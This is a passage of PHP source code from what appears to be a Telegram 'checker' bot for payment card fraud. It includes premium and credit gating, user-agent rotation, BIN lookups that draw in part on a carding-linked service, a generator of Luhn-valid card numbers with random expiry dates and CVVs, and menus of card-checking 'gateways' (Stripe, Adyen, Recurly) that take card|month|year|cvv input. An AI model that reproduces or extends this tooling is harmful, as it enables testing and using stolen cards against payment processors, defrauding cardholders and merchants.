    'reply_to_message_id'=>$message_id,
    'parse_mode'=>'HTML',
                'text' =>"<b>Bin Banned</b>"
                ]);       
        die();
    }
}
#------------------------------------------------------------------------------#
function is_bin_ban_userbot(){
    global $userId,$message_id,$chatId;
    if(true == verifniBan($userId)){
        bot('sendMessage', [
                'chat_id' =>$chatId,
    'reply_to_message_id'=>$message_id,
    'parse_mode'=>'HTML',
                'text' =>"<b>You are currently banned from the bot</b>."
                ]);       
        die();
    }
}
#------------------------------------------------------------------------------#
function is_valid_card_type($cc, $chatId, $message_id, $keyboard){
    $chem = substr($cc, 0, 1);
    $vaut = array(1, 2, 7, 8, 9, 0);
    if (in_array($chem, $vaut)) { 
        reply_to($chatId, $message_id, $keyboard, '<b>Este bot solo soporta Amex, Visa, MasterCard y Discover.</b>');
        exit();
        return false;
    } else {
        return true;
    }
}
#------------------------------------------------------------------------------#
function isOwner($userId) {
    global $Mi_Id;
    return strval($userId) === strval($Mi_Id);
}
function is_freeuser(){
    global $userId; global $Mi_Id; global $message_id; global $chatId;
    if(isOwner($userId)) return;
    if(true != verifiCharAdmin($chatId) AND true != verifiPremium($userId) AND true != verifiAdmin($userId)  AND true != veritimepremium($userId)){
      bot('sendMessage', [
                'chat_id' =>$chatId,
    'reply_to_message_id'=>$message_id,
    'parse_mode'=>'HTML',
                'text' =>"<b>Exclusive command for premium</b>",
                'reply_markup'=> json_encode(['inline_keyboard'=>[
                    [['text'=>"Buy",'url'=>getOwnerContactUrl()]]
                    ],'resize_keyboard'=>true])
                ]);       
    die();
            }
}
function is_premium(){
    global $userId; global $Mi_Id; global $message_id; global $chatId;
    if(isOwner($userId)) return;
    if (true != verifiPremium($userId) AND true != verifiAdmin($userId) AND true != veritimepremium($userId)) {
      bot('sendMessage', [
                'chat_id' =>$chatId,
    'reply_to_message_id'=>$message_id,
    'parse_mode'=>'HTML',
                'text' =>"<b>Exclusive command for premium</b>",
                'reply_markup'=> json_encode(['inline_keyboard'=>[
                    [['text'=>"Buy",'url'=>getOwnerContactUrl()]]
                    ],'resize_keyboard'=>true])
                ]);       
    die();
            }
        }
        
        
function AntiScript() {
    global $userId, $timestamp, $telegram, $chatId;
    $max_messages = 4; 
    $time_window = 15; 
    $reset_window = 4; 
    $file_path = "UserAntscript/user_{$userId}.txt";

    if (file_exists($file_path)) {
        $message_times = explode("\n", file_get_contents($file_path));
        $message_times = array_map('intval', $message_times); // Asegurarse de que los tiempos son enteros
    } else {
        $message_times = [];
    }

    $message_times = array_filter($message_times, function($time) use ($timestamp, $time_window) {
        return $time > $timestamp - $time_window;
    });

    $message_times[] = $timestamp;

    file_put_contents($file_path, implode("\n", $message_times));

    if (count($message_times) > 0 && $timestamp - $message_times[count($message_times) - 1] >= $reset_window) {
        unlink($file_path); // Borrar el archivo si la ventana de reseteo se cumple
        $message_times = [$timestamp]; // Reiniciar los tiempos de mensajes
    }

    $message_count = count($message_times);

    if ($message_count >= $max_messages) {
        $text = "Script detectado! userid : $userId";
        bot('sendMessage', ['chat_id'=>-1001959796322, 'message_id'=>$messageidtoedit, 'text'=>$text, 'parse_mode'=>'html', 'reply_to_message_id'=> $message_id]);
        die();
    }

}
        
#------------------------------------------------------------------------------#
function is_duro(){
    global $userId; global $Mi_Id; global $message_id; global $chatId;
    if(isOwner($userId)) return;
    if(true != verifiAdmin($userId)){
      bot('sendMessage', [
                'chat_id' =>$chatId,
    'reply_to_message_id'=>$message_id,
    'parse_mode'=>'HTML',
                'text' =>"<b>No tiene Permiso</b>",
                ]);       
    die();
            }
        }
#-----------------------------------------------------------------------------#
function is_credits(){
    global $userId; global $roles; global $message_id; global $chatId;
    echo "Procesando... 1 Filtro";
    $userId_escaped = pg_escape_string($roles, $userId);
    $result = @pg_query($roles, "SELECT creditos FROM creditos WHERE userdid='$userId_escaped' LIMIT 1");
    $count = $result ? pg_num_rows($result) : 0;
    $cred_count = 0;
    if ($result && $count > 0) {
        $user = pg_fetch_assoc($result);
        $cred_count = $user["creditos"] ?? 0;
    }
    if ($cred_count <= 5 || $count == 0) {
        echo "No tiene Creditos Suficientes";
        bot('sendMessage', [
            'chat_id' =>$chatId,
'reply_to_message_id'=>$message_id,
'parse_mode'=>'HTML',
            'text' =>"<b>You do not have enough credits</b>",
            'reply_markup'=> json_encode(['inline_keyboard'=>[
                [['text'=>"Buy",'url'=>getOwnerContactUrl()]]
                ],'resize_keyboard'=>true])
            ]);       
            die();
    }else{
        echo "Procesando .... $cred_count";
    }

}
#------------------------------------------------------------------------------#





function Exyrad($cc, $max_extra = 500){
  $bin = substr($cc, 0, 6);
  $extra = array();
  $value = 0;
  $extraFile = __DIR__ . "/extra.txt";
  
  if (file_exists($extraFile)) {
    $archibo = @fopen($extraFile, "r");
    if ($archibo) {
      while(!feof($archibo)){
        $Oksio = fgets($archibo);
        if (empty(trim($Oksio)) || strpos($Oksio, '#') === 0) {
          continue;
        }
        $binExtra = substr($Oksio, 0, 6);
        if($binExtra == $bin) {
          $masked = maskExtraCard(trim($Oksio));
          $extra[$value] = $masked . "\n";
          $value = $value + 1;   
        }
        if ($max_extra > 0 && $value >= $max_extra) {
          break;
        }
      }
      fclose($archibo);
    }
  }
  
  if (empty($extra)) {
    $generatedExtras = generateExtrasFromBin($bin, min($max_extra, 10));
    if (!empty($generatedExtras)) {
      $maskedExtras = array_map('maskExtraCard', $generatedExtras);
      return implode("\n", $maskedExtras);
    }
  }
  
  return implode("", $extra);       
}

function maskExtraCard($cardLine) {
  $parts = preg_split('/[|\/]/', $cardLine);
  if (count($parts) >= 3) {
    $cc = trim($parts[0]);
    $mes = trim($parts[1]);
    $ano = trim($parts[2]);
    $ccMasked = substr($cc, 0, -4) . 'XXXX';
    return $ccMasked . '|' . $mes . '|' . $ano;
  }
  return $cardLine;
}

function generateExtrasFromBin($bin, $count = 10) {
  $extras = array();
  
  $brand = 'visa';
  try {
    if (function_exists('bininfo')) {
      $binInfo = @bininfo($bin);
      if (!empty($binInfo) && isset($binInfo['brand'])) {
        $brand = strtolower($binInfo['brand']);
      }
    }
  } catch (Exception $e) {
    $brand = 'visa';
  }
  
  $firstDigit = substr($bin, 0, 1);
  if ($firstDigit == '3') {
    $brand = 'amex';
  } elseif ($firstDigit == '5') {
    $brand = 'mastercard';
  } elseif ($firstDigit == '6') {
    $brand = 'discover';
  }
  
  for ($i = 0; $i < $count; $i++) {
    $cardNumber = $bin;
    
    if ($brand == 'amex' || $brand == 'american express') {
      $remaining = 15 - strlen($bin);
      for ($j = 0; $j < $remaining - 1; $j++) {
        $cardNumber .= rand(0, 9);
      }
    } else {
      $remaining = 16 - strlen($bin);
      for ($j = 0; $j < $remaining - 1; $j++) {
        $cardNumber .= rand(0, 9);
      }
    }
    
    $cardNumber .= calculateLuhnCheckDigit($cardNumber);
    
    $month = str_pad(rand(1, 12), 2, '0', STR_PAD_LEFT);
    $year = rand(25, 29);
    $cvv = ($brand == 'amex' || $brand == 'american express') ? 
           str_pad(rand(0, 9999), 4, '0', STR_PAD_LEFT) : 
           str_pad(rand(0, 999), 3, '0', STR_PAD_LEFT);
    
    $extras[] = "$cardNumber|$month|$year|$cvv";
  }
  
  return $extras;
}

function calculateLuhnCheckDigit($number) {
  $sum = 0;
  $length = strlen($number);
  $parity = $length % 2;
  
  for ($i = 0; $i < $length; $i++) {
    $digit = (int)$number[$i];
    if ($i % 2 == $parity) {
      $digit *= 2;
      if ($digit > 9) {
        $digit -= 9;
      }
    }
    $sum += $digit;
  }
  
  return (10 - ($sum % 10)) % 10;
}




function Credis($userId)
{
    global $roles;
    $userId = pg_escape_string($roles, $userId);
    $veripremium = "SELECT * FROM creditos WHERE userdid='$userId'";
    $res = @pg_query($roles, $veripremium);
    if ($res && pg_num_rows($res) != 0) {
        while ($fila = pg_fetch_array($res)) {
            $row = array();
            $fila[$row];
            return $fila;
        }
    } else {
        return False;
    }
}

function random_ua() {
    $tiposDisponiveis = array("Chrome", "Firefox", "Opera", "Explorer");
    $tipoNavegador = $tiposDisponiveis[array_rand($tiposDisponiveis)];
    switch ($tipoNavegador) {
        case 'Chrome':
            $navegadoresChrome = array("Mozilla/5.0 (Windows NT 6.1) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/41.0.2228.0 Safari/537.36",
                'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_10_1) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/41.0.2227.1 Safari/537.36',
                'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/41.0.2227.0 Safari/537.36',
                'Mozilla/5.0 (Windows NT 6.1; WOW64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/41.0.2227.0 Safari/537.36',
                'Mozilla/5.0 (Windows NT 6.3; WOW64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/41.0.2226.0 Safari/537.36',
                'Mozilla/5.0 (Windows NT 6.4; WOW64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/41.0.2225.0 Safari/537.36',
                'Mozilla/5.0 (Windows NT 6.3; WOW64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/41.0.2225.0 Safari/537.36',
                'Mozilla/5.0 (Windows NT 5.1) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/41.0.2224.3 Safari/537.36',
                'Mozilla/5.0 (Windows NT 10.0) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/40.0.2214.93 Safari/537.36',
                'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_10_1) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/37.0.2062.124 Safari/537.36',
            );
            return $navegadoresChrome[array_rand($navegadoresChrome)];
            break;
        case 'Firefox':
            $navegadoresFirefox = array("Mozilla/5.0 (Windows NT 6.1; WOW64; rv:40.0) Gecko/20100101 Firefox/40.1",
                'Mozilla/5.0 (Windows NT 6.3; rv:36.0) Gecko/20100101 Firefox/36.0',
                'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_10; rv:33.0) Gecko/20100101 Firefox/33.0',
                'Mozilla/5.0 (X11; Linux i586; rv:31.0) Gecko/20100101 Firefox/31.0',
                'Mozilla/5.0 (Windows NT 6.1; WOW64; rv:31.0) Gecko/20130401 Firefox/31.0',
                'Mozilla/5.0 (Windows NT 5.1; rv:31.0) Gecko/20100101 Firefox/31.0',
                'Mozilla/5.0 (Windows NT 6.1; WOW64; rv:29.0) Gecko/20120101 Firefox/29.0',
                'Mozilla/5.0 (Windows NT 6.1; Win64; x64; rv:25.0) Gecko/20100101 Firefox/29.0',
                'Mozilla/5.0 (X11; OpenBSD amd64; rv:28.0) Gecko/20100101 Firefox/28.0',
                'Mozilla/5.0 (X11; Linux x86_64; rv:28.0) Gecko/20100101 Firefox/28.0',
            );
            return $navegadoresFirefox[array_rand($navegadoresFirefox)];
            break;
        case 'Opera':
            $navegadoresOpera = array("Opera/9.80 (Windows NT 6.0) Presto/2.12.388 Version/12.14",
                'Opera/9.80 (X11; Linux i686; Ubuntu/14.10) Presto/2.12.388 Version/12.16',
                'Mozilla/5.0 (Windows NT 6.0; rv:2.0) Gecko/20100101 Firefox/4.0 Opera 12.14',
                'Mozilla/5.0 (compatible; MSIE 9.0; Windows NT 6.0) Opera 12.14',
                'Opera/12.80 (Windows NT 5.1; U; en) Presto/2.10.289 Version/12.02',
                'Opera/9.80 (Windows NT 6.1; U; es-ES) Presto/2.9.181 Version/12.00',
                'Opera/9.80 (Windows NT 5.1; U; zh-sg) Presto/2.9.181 Version/12.00',
                'Opera/12.0(Windows NT 5.2;U;en)Presto/22.9.168 Version/12.00',
                'Opera/12.0(Windows NT 5.1;U;en)Presto/22.9.168 Version/12.00',
            );
            return $navegadoresOpera[array_rand($navegadoresOpera)];
            break;
        case 'Explorer':
            $navegadoresOpera = array("Mozilla/5.0 (Windows NT 6.1; WOW64; Trident/7.0; AS; rv:11.0) like Gecko",
                'Mozilla/5.0 (compatible, MSIE 11, Windows NT 6.3; Trident/7.0; rv:11.0) like Gecko',
                'Mozilla/1.22 (compatible; MSIE 10.0; Windows 3.1)',
                'Mozilla/5.0 (compatible; MSIE 9.0; Windows NT 6.1; WOW64; Trident/5.0; .NET CLR 3.5.30729; .NET CLR 3.0.30729; .NET CLR 2.0.50727; Media Center PC 6.0)',
                'Mozilla/5.0 (compatible; MSIE 10.0; Windows NT 7.0; InfoPath.3; .NET CLR 3.1.40767; Trident/6.0; en-IN)',
            );
            return $navegadoresOpera[array_rand($navegadoresOpera)];
            break;
    }
}

function infouser($userId) {
    global $roles;
    $userId = pg_escape_string($roles, $userId);
    $query = "SELECT * FROM prmiumtime WHERE userid = '$userId' LIMIT 1";
    $result = @pg_query($roles, $query);
    
    if ($result && pg_num_rows($result) > 0) {
        return pg_fetch_assoc($result);
    }
    return [];
}

function CookieMx($userId) {
    global $roles;
    
    $userId = pg_escape_string($roles, $userId);
    $query = "SELECT * FROM Amx_cookie WHERE userid='$userId' LIMIT 1";
    $result = @pg_query($roles, $query);

    if ($result && pg_num_rows($result) > 0) {
        return pg_fetch_assoc($result);
    }

    return false;
}


function logsummary($summary){
    bot('sendmessage',[
        'chat_id'=> -1001959796322,
        'text'=>$summary,
        'parse_mode'=>'html'
        
    ]);
}

Function deltecred($id){
    global $roles;
    echo "Procesando... 1";
    $id_escaped = pg_escape_string($roles, $id);
    $result = @pg_query($roles, "SELECT creditos FROM creditos WHERE userdid='$id_escaped' LIMIT 1");
    $count = $result ? pg_num_rows($result) : 0;
    if ($count == 0) {
        echo "Does not exist db";
        return;
    }
    echo "Procesando... 2";
    $user = pg_fetch_assoc($result);
    $cred_count = $user["creditos"] ?? 0;
    if ($cred_count <= 0){
        @pg_query($roles, "DELETE FROM creditos WHERE userdid='$id_escaped'");
        echo 'successfully deleted';
    }else{
        echo "Aun Tiene Suficiente Creditos $cred_count";  
    }
}

function USERCRED($userID){
        global $roles;
        $userID = pg_escape_string($roles, $userID);
        $veripremium = "SELECT * FROM creditos WHERE userdid='$userID'";
        $res = @pg_query($roles, $veripremium);
        if ($res && pg_num_rows($res) != 0) {
            return true;
        }else{
            return False;
        }
    }
    

function antispFree($userID){
        global $roles;
         $sql = "UPDATE antispam set last_checked_on = '".time()."' WHERE userid = '$userID'";
         $result21 = pg_query($roles, $sql);
        }
    
function antisppre($userID){
        global $roles;
         $sql = "UPDATE antispampremiun set last_checked_on = '".time()."' WHERE userid = '$userID'";
         $result21 = pg_query($roles, $sql);
        }
        
function bininfo($bin) {
    global $base_bot, $roles;
    
    $countryEmojis = [
        'US' => '🇺🇸', 'CA' => '🇨🇦', 'GB' => '🇬🇧', 'MX' => '🇲🇽', 'BR' => '🇧🇷',
        'AR' => '🇦🇷', 'CO' => '🇨🇴', 'CL' => '🇨🇱', 'PE' => '🇵🇪', 'VE' => '🇻🇪',
        'ES' => '🇪🇸', 'FR' => '🇫🇷', 'DE' => '🇩🇪', 'IT' => '🇮🇹', 'PT' => '🇵🇹',
        'AU' => '🇦🇺', 'NZ' => '🇳🇿', 'JP' => '🇯🇵', 'CN' => '🇨🇳', 'IN' => '🇮🇳',
        'RU' => '🇷🇺', 'KR' => '🇰🇷', 'SA' => '🇸🇦', 'AE' => '🇦🇪', 'ZA' => '🇿🇦',
        'NL' => '🇳🇱', 'BE' => '🇧🇪', 'SE' => '🇸🇪', 'NO' => '🇳🇴', 'DK' => '🇩🇰',
        'FI' => '🇫🇮', 'PL' => '🇵🇱', 'CH' => '🇨🇭', 'AT' => '🇦🇹', 'IE' => '🇮🇪',
        'TR' => '🇹🇷', 'GR' => '🇬🇷', 'IL' => '🇮🇱', 'EG' => '🇪🇬', 'NG' => '🇳🇬',
        'PH' => '🇵🇭', 'TH' => '🇹🇭', 'VN' => '🇻🇳', 'ID' => '🇮🇩', 'MY' => '🇲🇾',
        'SG' => '🇸🇬', 'HK' => '🇭🇰', 'TW' => '🇹🇼', 'PK' => '🇵🇰', 'BD' => '🇧🇩',
        'EC' => '🇪🇨', 'UY' => '🇺🇾', 'PY' => '🇵🇾', 'BO' => '🇧🇴', 'CR' => '🇨🇷',
        'PA' => '🇵🇦', 'GT' => '🇬🇹', 'HN' => '🇭🇳', 'SV' => '🇸🇻', 'NI' => '🇳🇮',
        'DO' => '🇩🇴', 'PR' => '🇵🇷', 'CU' => '🇨🇺', 'JM' => '🇯🇲', 'TT' => '🇹🇹',
    ];
    
    $defaultResult = [
        'bin' => $bin,
        'type' => 'Unknown',
        'bank' => 'Unknown',
        'brand' => 'Unknown',
        'level' => 'Unknown',
        'country' => 'Unknown',
        'Emoji' => '🏳️'
    ];
    
    if(empty($bin) || !ctype_digit($bin) || strlen($bin) < 6) {
        return $defaultResult;
    }
    
    $bin = substr($bin, 0, 6);
    
    $base_bot->conectar();
    $binEscaped = pg_escape_string($roles, $bin);
    $query = "SELECT * FROM bins WHERE bin='$binEscaped' LIMIT 1";
    $result = $base_bot->consulta($query);
    
    if (!empty($result[0]['bin'])) {
        return $result[0];
    }
    
    $binData = null;
    
    $ch = curl_init();
    curl_setopt($ch, CURLOPT_URL, "https://lookup.binlist.net/" . $bin);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
    curl_setopt($ch, CURLOPT_HTTPHEADER, array('Accept-Version: 3'));
    curl_setopt($ch, CURLOPT_TIMEOUT, 5);
    curl_setopt($ch, CURLOPT_CONNECTTIMEOUT, 3);
    $response = curl_exec($ch);
    $httpCode = curl_getinfo($ch, CURLINFO_HTTP_CODE);
    curl_close($ch);
    
    if ($httpCode == 200 && !empty($response)) {
        $data = json_decode($response, true);
        if ($data && isset($data['scheme'])) {
            $countryCode = $data['country']['alpha2'] ?? '';
            $binData = [
                'bin' => $bin,
                'type' => ucfirst($data['type'] ?? 'Unknown'),
                'bank' => $data['bank']['name'] ?? 'Unknown',
                'brand' => ucfirst($data['scheme'] ?? 'Unknown'),
                'level' => $data['brand'] ?? 'Unknown',
                'country' => $data['country']['name'] ?? 'Unknown',
                'Emoji' => $countryEmojis[$countryCode] ?? '🏳️'
            ];
        }
    }
    
    if (!$binData) {
        $ch = curl_init();
        curl_setopt($ch, CURLOPT_URL, "https://data.handyapi.com/bin/" . $bin);
        curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
        curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
        curl_setopt($ch, CURLOPT_TIMEOUT, 5);
        curl_setopt($ch, CURLOPT_CONNECTTIMEOUT, 3);
        curl_setopt($ch, CURLOPT_HTTPHEADER, array(
            'Accept: application/json',
            'User-Agent: Mozilla/5.0'
        ));
        $response = curl_exec($ch);
        $httpCode = curl_getinfo($ch, CURLINFO_HTTP_CODE);
        curl_close($ch);
        
        if ($httpCode == 200 && !empty($response)) {
            $data = json_decode($response, true);
            if ($data && isset($data['Scheme'])) {
                $countryCode = $data['Country']['A2'] ?? '';
                $binData = [
                    'bin' => $bin,
                    'type' => ucfirst($data['Type'] ?? 'Unknown'),
                    'bank' => $data['Issuer'] ?? 'Unknown',
                    'brand' => ucfirst($data['Scheme'] ?? 'Unknown'),
                    'level' => $data['CardTier'] ?? 'Unknown',
                    'country' => $data['Country']['Name'] ?? 'Unknown',
                    'Emoji' => $countryEmojis[$countryCode] ?? '🏳️'
                ];
            }
        }
    }
    
    if (!$binData) {
        $ch = curl_init();
        curl_setopt($ch, CURLOPT_URL, "https://bins.antipublic.cc/bins/" . $bin);
        curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
        curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
        curl_setopt($ch, CURLOPT_TIMEOUT, 5);
        curl_setopt($ch, CURLOPT_CONNECTTIMEOUT, 3);
        curl_setopt($ch, CURLOPT_HTTPHEADER, array(
            'Accept: application/json',
            'User-Agent: Mozilla/5.0'
        ));
        $response = curl_exec($ch);
        $httpCode = curl_getinfo($ch, CURLINFO_HTTP_CODE);
        curl_close($ch);
        
        if ($httpCode == 200 && !empty($response)) {
            $data = json_decode($response, true);
            if ($data && isset($data['brand'])) {
                $countryCode = $data['country_code'] ?? '';
                $binData = [
                    'bin' => $bin,
                    'type' => ucfirst($data['type'] ?? 'Unknown'),
                    'bank' => $data['bank'] ?? 'Unknown',
                    'brand' => ucfirst($data['brand'] ?? 'Unknown'),
                    'level' => $data['level'] ?? 'Unknown',
                    'country' => $data['country'] ?? 'Unknown',
                    'Emoji' => $countryEmojis[$countryCode] ?? '🏳️'
                ];
            }
        }
    }
    
    if ($binData) {
        try {
            $insertQuery = "INSERT INTO bins (bin, type, bank, brand, level, country, \"Emoji\") 
                           VALUES ('".pg_escape_string($roles, $binData['bin'])."', 
                                   '".pg_escape_string($roles, $binData['type'])."',
                                   '".pg_escape_string($roles, $binData['bank'])."',
                                   '".pg_escape_string($roles, $binData['brand'])."',
                                   '".pg_escape_string($roles, $binData['level'])."',
                                   '".pg_escape_string($roles, $binData['country'])."',
                                   '".pg_escape_string($roles, $binData['Emoji'])."')
                           ON CONFLICT (bin) DO NOTHING";
            @pg_query($roles, $insertQuery);
        } catch (Exception $e) {
        }
        return $binData;
    }
    
    return $defaultResult;
}

#..... Verifcador Chat...#
function verifiCharAdmin($userID){
        global $roles;
        $userID = pg_escape_string($roles, $userID);
        $chatidd = "SELECT * FROM gruoptime WHERE groupid='$userID'";
        $res = @pg_query($roles, $chatidd);
        if ($res && pg_num_rows($res) != 0) {
            return true;
        }else{
            return False;
        }
    }
    
function griuppremi($bin){ 
    global $base_bot;
    $base_bot->conectar();
    $query = "SELECT timedate FROM gruoptime WHERE gruopid=$bin";
    $query = $base_bot->consulta($query);
    

    return $query[0]['timedate'];
}
function getUserRank($userId, $chatId, $Mi_Id) {
    $nui = infouser($userId);
    $Rank = $nui['apodo'];
    if (isOwner($userId)) {
        $Rank = "Owner";
    } elseif (verifiAdmin($userId)) {
        $Rank = "Admin";
    } elseif (veritimepremium($userId)) {
        $Rank = $nui['apodo'] ?: "Premium";
    } elseif (verifiCharAdmin($chatId)) {
        $Rank = "Free User";
    } elseif (verifiUser($userId)) {
        $Rank = "Free user";
    } else {
        $Rank = "Free user";
    }
    return $Rank;
}

function check_bin_and_user_status($lista, $chatId, $message_id, $keyboard, $userId) {
    $bin = substr($lista, 0, 6);
    $bines = bannedbin($bin);
    if ($bines == true) {
        return reply_to($chatId, $message_id, $keyboard, "<b>Bin Banned</b>.");
        exit();
    }
    if ($userId == verifniBan($userId)) {
        return sendMessage($chatId, $keyboard, "<b>🚷- [Status Ban] Te Encuentra ban no puedes hacer uso de ningún comando del bot%0AID : $userId</b>.");
        die();
    }
}


function deletegroup($userId)
{
    global $roles;
    $remainingTime = griuppremi($userId) - time();

    if ($remainingTime <= 0){
        $sql = "DELETE FROM gruoptime WHERE gruopid=$userId";
        if (pg_query($roles, $sql)) {
            logsummary("<b>El Chat Id = <code>$userId </code>ha sido eliminado de Grupo.</b>");
        } else {
            #logsummary("<b>Ha ocurrido un error al eliminar el usuario $userId de Premium: " . pg_last_error($roles) . "</b>");
        }
    }
}


function editMessageCaption($cchatid2,$keyboard,$message,$message_id2) {
       
    $url = $GLOBALS['website']."/editMessageCaption?chat_id=".$cchatid2."&caption=".$message."&reply_to_message_id=".$message_id2."&parse_mode=HTML";
    file_get_contents($url);
   
}


function Gater($Gaterr){
    global $roles;
    $veripremium = "SELECT * FROM gateroff WHERE Gater='$Gaterr'";
    $res = @pg_query($roles, $veripremium);
    if ($res === false) {
        return false;
    }
    if (pg_num_rows($res) != 0) {
        return true;
    }else{
        #logsummary("ERROR");
        return False;
    }
}

function is_gateroff($input) {
global $message_id,$chatId,$roles;
    $input_escaped = pg_escape_string($roles, $input);
    $result = @pg_query($roles, "SELECT status, razon, date FROM gateroff WHERE gater='$input_escaped' LIMIT 1");
    if ($result && pg_num_rows($result) > 0) {
        $gate = pg_fetch_assoc($result);
        $reason = $gate['razon'] ?? '';
        $date = $gate['date'] ?? '';
        $status = $gate['status'] ?? 'ONLINE';
    } else {
        $result2 = @pg_query($roles, "SELECT status FROM gater_status WHERE gateway='$input_escaped' LIMIT 1");
        if ($result2 && pg_num_rows($result2) > 0) {
            $gate = pg_fetch_assoc($result2);
            $status = $gate['status'] ?? 'ONLINE';
        } else {
            $status = 'ONLINE';
        }
        $reason = '';
        $date = '';
    }
    if(strtoupper($status) == "OFF") {
        bot('sendMessage', [
      'chat_id' => $chatId,
      'reply_to_message_id' => $message_id,
      'parse_mode' => 'HTML',
      'text' => "<b>Gateway $input ️\nCommand Inactive Since:<code> $date </code>\nComment: $reason</b>"
    ]);
    die();
        
    } 
}



// =====================================================
// FUNCIONES DE PROXY - CENTRALIZADAS EN ProxyManager.php
// =====================================================
// Las siguientes funciones ahora están definidas en ProxyManager.php:
// - socks5() -> ProxyManager::getSocks5()
// - rotate() -> ProxyManager::getRotate()
// - Rotate_V2() -> ProxyManager::getRotate()
// - BotProxyUser() -> ProxyManager::getRotate()
// - BotProxyUrl() -> ProxyManager::getSocks5()
// - getRandomProxy() -> ProxyManager::getProxy()
// - setupCurlProxy() -> Configura proxy en curl handle
//
// Ver ProxyManager.php para la implementación completa
// =====================================================


function StuGta($Gas){
    if(Gater($Gas) == $Gas){
        return "<code>Mant! ⚠️</code>";
    } else {
        return "<code>ON! ✅</code>";
    }
}

function StateGater($Gas,$comando) {
    $gaterResult = Gater($Gas);
    $gatewayAuth = "ϟ Gateway $Gas - Premium";

    if ($gaterResult == $Gas) {
        return "<b>$gatewayAuth \nFormato  » <code>/$comando card|month|year|cvv</code> </b>\nStatus: [<code>Mant! ⚠️</code>]  \nComment » None";
    } else {
        return "<b>$gatewayAuth \nFormato  » <code>/$comando card|month|year|cvv</code> </b>\nStatus: [<code>ON! ✅</code>] \nComment » None";
    }
}


function gaterfrom($name,$comando,$type,$pasarela) {
    global $roles;
    $name_escaped = pg_escape_string($roles, $name);
    $result = @pg_query($roles, "SELECT status FROM gater_status WHERE gateway = '$name_escaped'");
    $ays = 'OFF';
    if ($result && pg_num_rows($result) > 0) {
        $row = pg_fetch_assoc($result);
        $ays = $row['status'] ?? 'OFF';
    }
    
    if($ays == 'ONLINE'){
        $text = "<b>Name: <code>$name</code> | Pasarela: <code>$pasarela</code>
Format: <code>/$comando card|month|year|cvv</code>
Plan: <code>$type</code> | Status: <code>ON! ✅</code></b>";
        return $text;
    } else {
        $text = "<b>Name: <code>$name</code> | Pasarela: <code>$pasarela</code>
Format: <code>/$comando card|month|year|cvv</code>
Plan: <code>$type</code> | Status: <code>Mant! ⚠️</code></b>";
        return $text;
    }
}


#GATER Auth
if ($cdata2 == "auth2"){
    if ($queryOriginId !== null && $queryOriginId != $queryUserId) {
        $response = "Access denied, use your own buttons";
        answerCallbackQuery($queryId, $response, true);
        exit;
}
$userIdForLang = $queryOriginId ?? $queryUserId;
$idioma_cambiar = trim(IdiomaUser($userIdForLang));
if(empty($idioma_cambiar)){
  $idioma_cambiar = 'en';
}
    $keyboard = [
    'inline_keyboard' => [
        [
            ['text' => '«'.traducir("tools",$idioma_cambiar).'»', 'callback_data' => 'tool'],
            ['text' => 'Back', 'callback_data' => 'auth']
           
        ]
        ]];
        
//-----------------------




$freecommands = urlencode(traducir("<b>Commands: >_$-Auth! Gateways = Page: (2/2)
━ • ━━━━━━━━━━ • ━
".gaterfrom("Michilopotzli","mt","Premium","Moneri")."
━ • ━━━━━━━━━━ • ━
".gaterfrom("Recurly","chk","Free User","Recurly")."
━ • ━━━━━━━━━━ • ━
".gaterfrom("Anya","an","Free User","Add Payment")."
━ • ━━━━━━━━━━ • ━
".gaterfrom("AliNova","ali","Premium","Adyen Auth")."
━ • ━━━━━━━━━━ • ━
".gaterfrom("Trvil","tlv","Premium","Auth")."
━ • ━━━━━━━━━━ • ━</b>",$idioma_cambiar));


$free = json_encode($keyboard);
        $hasPhoto = isset($query["message"]["photo"]) || isset($query["message"]["caption"]);
        if ($hasPhoto) {
            file_get_contents("$website/editMessageCaption?chat_id=$cchatid2&caption=$freecommands&message_id=$cmessage_id2&parse_mode=HTML&reply_markup=$free");
        } else {
            file_get_contents("$website/editMessageText?chat_id=$cchatid2&text=$freecommands&message_id=$cmessage_id2&parse_mode=HTML&reply_markup=$free");
        }
        }
        
        
if ($cdata2 == "auth"){
    if ($queryOriginId !== null && $queryOriginId != $queryUserId) {
        $response = "Access denied, use your own buttons";
        answerCallbackQuery($queryId, $response, true);
        exit;
}

$userIdForLang = $queryOriginId ?? $queryUserId;
$idioma_cambiar = trim(IdiomaUser($userIdForLang));
if(empty($idioma_cambiar)){
  $idioma_cambiar = 'en';
}

    $keyboard = [
    'inline_keyboard' => [
        [
            ['text' => '«'.traducir("tools",$idioma_cambiar).'»', 'callback_data' => 'tool'],
            ['text' => 'Next', 'callback_data' => 'auth2'],
            ['text' => 'Back', 'callback_data' => 'tpgate']
           
        ]
        ]];
        


//-----------------------

$freecommands = urlencode(traducir("<b>Commands: >_$-Auth! Gateways = Page: (1/2)
━ • ━━━━━━━━━━ • ━
".gaterfrom("Morbiut","mbt","Free User","Stripe Auth")."
━ • ━━━━━━━━━━ • ━
".gaterfrom("Auth","at","Free User","Stripe Auth")."
━ • ━━━━━━━━━━ • ━
".gaterfrom("Nova","au","Premium","Add Payment")."
━ • ━━━━━━━━━━ • ━
".gaterfrom("Auth 2","nks","Free User","Stripe Auth")."
━ • ━━━━━━━━━━ • ━
".gaterfrom("Kroon","ko","Premium","Stripe Auth")."
━ • ━━━━━━━━━━ • ━</b>","en",$idioma_cambiar));




$free = json_encode($keyboard);
        $hasPhoto = isset($query["message"]["photo"]) || isset($query["message"]["caption"]);
        if ($hasPhoto) {
